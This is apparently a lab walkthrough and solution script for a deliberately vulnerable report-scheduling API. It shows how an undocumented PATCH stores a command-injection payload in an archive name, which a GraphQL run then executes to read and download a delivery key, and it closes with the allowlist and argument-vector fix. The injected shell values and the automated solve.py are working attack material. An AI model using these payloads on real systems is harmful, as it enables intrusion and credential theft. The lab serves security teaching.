# Walkthrough — Automation API: a report schedule patched, run and collected

**Account:** `marcus.chen` (Operator) · **APIs:** REST `http://127.0.0.1:8480/api/v2` and the ops console GraphQL
`http://127.0.0.1:8480/graphql` · **Worker:** `sched-api-01` (Debian, `/bin/sh` = dash)

The chain: **find** a method the reference hides (REST `OPTIONS`) → **store** a value through it (REST `PATCH`, a
JSON merge patch) → **run** it from another API (GraphQL `runReportSchedule`) → **collect** what it wrote (REST
download). Two techniques meet: second-order injection and output redirection.

## 1. Get a key and read what is documented

1. Sign in to NexaOps as `marcus.chen`, open **My account → API access** (or **Developers**) and copy the key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   AUTH="Authorization: Bearer $NEXAOPS_API_KEY"
   ```

2. The OpenAPI document has three report schedule operations, all reads:

   ```bash
   curl -s $NX/api/openapi.json | python3 -c '
   import json, sys
   paths = json.load(sys.stdin)["paths"]
   for p in paths:
       if p.startswith("/v2/reports/"): print(p, list(paths[p]))'
   ```

   `/v2/reports/schedules ['get']`, `/v2/reports/schedules/{id} ['get']`, `/v2/reports/exports ['get']`,
   `/v2/reports/exports/{file} ['get']`. The list's description says a schedule runs nightly "or on demand from the
   ops console (GraphQL `runReportSchedule`)".

3. List the schedules and the finished archives:

   ```bash
   curl -s -H "$AUTH" $NX/api/v2/reports/schedules
   curl -s -H "$AUTH" $NX/api/v2/reports/exports
   ```

   `RS-2041` "Weekly capacity" (yours) writes `weekly-capacity.tar.gz`; the export folder holds the three archives.

## 2. The way in: ask the server, not the reference

4. `OPTIONS` asks which methods a resource accepts:

   ```bash
   curl -s -i -X OPTIONS $NX/api/v2/reports/schedules/RS-2041 | grep -i '^allow'
   ```

   ```http
   Allow: HEAD, OPTIONS, PATCH, GET
   ```

   **PATCH** is answered but documented nowhere. It is what the console's front end uses to rename archives.

5. Try it with ordinary JSON:

   ```bash
   curl -s -X PATCH -H "$AUTH" -H 'Content-Type: application/json' \
     -d '{"archiveName": "capacity-fra1.tar.gz"}' $NX/api/v2/reports/schedules/RS-2041
   ```

   `415 unsupported_media_type`: `Send the body as application/merge-patch+json.` — a JSON merge patch (RFC 7396):
   a JSON object holding only the fields to change.

   ```bash
   curl -s -X PATCH -H "$AUTH" -H 'Content-Type: application/merge-patch+json' \
     -d '{"archiveName": "capacity-fra1.tar.gz"}' $NX/api/v2/reports/schedules/RS-2041
   ```

   The schedule now writes `capacity-fra1.tar.gz`. `{"owner": "x"}` gets `422` (only `name` and `archiveName`
   change); `"capacity.zip"` gets `400`: `archiveName must end in .tar.gz (120 characters at most).` That suffix is
   the only rule.

## 3. Run the schedule from the ops console

6. Introspection on `/graphql` shows `Mutation.runReportSchedule(id: ID!)`. Run the schedule:

   ```bash
   curl -s -H "$AUTH" -H 'Content-Type: application/json' $NX/graphql \
     -d '{"query": "mutation { runReportSchedule(id: \"RS-2041\") { id status archiveName finishedAt } }"}'
   ```

   `"status": "ok"`, and `GET /api/v2/reports/exports` now lists `capacity-fra1.tar.gz`. Nothing else comes back:
   whatever runs, the caller only learns ok or failed.

7. Find out what the name goes into. Store `my report.tar.gz` (it ends in `.tar.gz`) and run the schedule again:
   `"status": "failed"`, and the export folder now holds a file called **`my`**. The name was split at the space
   into two words: it is pasted into a **shell command line** (`tar -czf my report.tar.gz …`), run inside the
   export folder. Put the original name back.

## 4. Store a command, run it, collect its output

8. A run is blind, but it runs **inside the export folder**, and the export folder is downloadable. Redirect output
   there. Keep the `.tar.gz` ending at the very end, behind a comment:

   ```bash
   curl -s -X PATCH -H "$AUTH" -H 'Content-Type: application/merge-patch+json' \
     -d '{"archiveName": "a.tar.gz -C ../reports . ; ls ../conf > conf.txt ; #.tar.gz"}' \
     $NX/api/v2/reports/schedules/RS-2041
   curl -s -H "$AUTH" -H 'Content-Type: application/json' $NX/graphql \
     -d '{"query": "mutation { runReportSchedule(id: \"RS-2041\") { status } }"}'
   curl -s -H "$AUTH" $NX/api/v2/reports/exports/conf.txt
   ```

   `delivery.key` and `scheduler.conf` — the scheduler's configuration sits one folder up, in `../conf`.

9. The same three requests with `cat ../conf/delivery.key > delivery.txt`:

   ```bash
   curl -s -X PATCH -H "$AUTH" -H 'Content-Type: application/merge-patch+json' \
     -d '{"archiveName": "a.tar.gz -C ../reports . ; cat ../conf/delivery.key > delivery.txt ; #.tar.gz"}' \
     $NX/api/v2/reports/schedules/RS-2041
   curl -s -H "$AUTH" -H 'Content-Type: application/json' $NX/graphql \
     -d '{"query": "mutation { runReportSchedule(id: \"RS-2041\") { status } }"}'
   curl -s -H "$AUTH" $NX/api/v2/reports/exports/delivery.txt
   ```

   The download is the delivery key, `rdk-` and 24 hex digits. The worker ran:

   ```sh
   cd exports && tar -czf a.tar.gz -C ../reports . ; cat ../conf/delivery.key > delivery.txt ; #.tar.gz -C ../reports .
   ```

The stored request as raw HTTP:

```http
PATCH /api/v2/reports/schedules/RS-2041 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/merge-patch+json

{"archiveName": "a.tar.gz -C ../reports . ; cat ../conf/delivery.key > delivery.txt ; #.tar.gz"}
```

Set the archive name back to `weekly-capacity.tar.gz` afterwards (the solution script does).

## How completion is detected

The worker checks every download from its export folder: the lab is solved when a file downloaded through the
Automation API contains the current delivery key (rotated on every reset) while the worker runs its vulnerable
implementation. Nothing matches payload strings.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the schedules).
2. Renaming to `capacity-fra1.tar.gz` and running still work.
3. The payload gets `400`: `archiveName must be 1 to 40 lower-case letters, digits or - followed by .tar.gz.` A
   name stored before the switch is refused when the schedule runs, and nothing reaches a shell.

## Why the fix works

```python
ARCHIVE_RE = re.compile(r"[a-z0-9-]{1,40}\.tar\.gz")            # checked when stored and again when run
if not ARCHIVE_RE.fullmatch(archive):
    raise UserError("The schedule's archive name is not valid. " + ARCHIVE_RULE)
ctx.run(["tar", "-czf", f"exports/{archive}", "-C", "reports", "."])   # one argument, no shell
```

A suffix check describes a file type; it says nothing about what a shell does with the rest of the string. The
allowlist bounds the value wherever it enters, and the argument vector means no shell ever reads it — so neither
the hidden route nor a later run through another API can turn it into a command.

## Solution script

`labs/rest-report-schedule-patch-chain/solve.py` runs the whole chain (Python 3, standard library only):

```bash
python3 labs/rest-report-schedule-patch-chain/solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 43 solution: a report schedule patched, run and collected.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, finds the PATCH that OPTIONS shows on a report
schedule, stores an archive name that redirects a command's output into the export folder, runs the schedule
through the ops console GraphQL, and downloads the file the command wrote. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None, content_type: str | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if content_type:
        request.add_header("Content-Type", content_type)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, exc.read()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The documented list: schedule ids and their archive names.
    status, _, body = call("GET", f"{base}/api/v2/reports/schedules", key)
    if status != 200:
        fail(f"listing schedules failed: {status}")
    schedule = next(item for item in json.loads(body)["items"] if item["owner"] == "marcus.chen")
    sid, original = schedule["id"], schedule["archiveName"]
    print(f"[+] schedule {sid} writes {original}")

    # 2. The way in: OPTIONS lists a PATCH the API reference does not.
    status, headers, _ = call("OPTIONS", f"{base}/api/v2/reports/schedules/{sid}", key)
    allowed = {m.strip() for m in (headers.get("Allow") or "").split(",")}
    if "PATCH" not in allowed:
        fail(f"no PATCH on the schedule (Allow: {headers.get('Allow')})")
    print(f"[+] OPTIONS {sid}: Allow: {headers.get('Allow')}")

    def run_with(archive_name: str, output_file: str) -> bytes:
        # 3. Store the archive name (JSON merge patch only), 4. run it from the ops console, 5. download.
        patch = json.dumps({"archiveName": archive_name}).encode()
        status, _, body = call("PATCH", f"{base}/api/v2/reports/schedules/{sid}", key, patch,
                               "application/merge-patch+json")
        if status != 200:
            fail(f"PATCH refused ({status}): {body.decode(errors='replace')}")
        query = {"query": "mutation($id: ID!) { runReportSchedule(id: $id) { status } }", "variables": {"id": sid}}
        status, _, body = call("POST", f"{base}/graphql", key, json.dumps(query).encode(), "application/json")
        result = json.loads(body)
        if status != 200 or result.get("errors"):
            fail(f"runReportSchedule failed: {body.decode(errors='replace')}")
        status, _, body = call("GET", f"{base}/api/v2/reports/exports/{output_file}", key)
        if status != 200:
            fail(f"{output_file} was not written ({status})")
        return body

    listing = run_with("a.tar.gz -C ../reports . ; ls ../conf > conf.txt ; #.tar.gz", "conf.txt").decode()
    print(f"[+] ../conf holds: {' '.join(listing.split())}")
    key_file = next((name for name in listing.split() if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in ../conf")
    secret = run_with(f"a.tar.gz -C ../reports . ; cat ../conf/{key_file} > delivery.txt ; #.tar.gz",
                      "delivery.txt").decode().strip()
    if not re.fullmatch(r"rdk-[0-9a-f]{24}", secret):
        fail(f"unexpected content: {secret!r}")
    # Leave the schedule as it was.
    call("PATCH", f"{base}/api/v2/reports/schedules/{sid}", key, json.dumps({"archiveName": original}).encode(),
         "application/merge-patch+json")
    print(f"[+] report delivery key: {secret}")


if __name__ == "__main__":
    main()
```
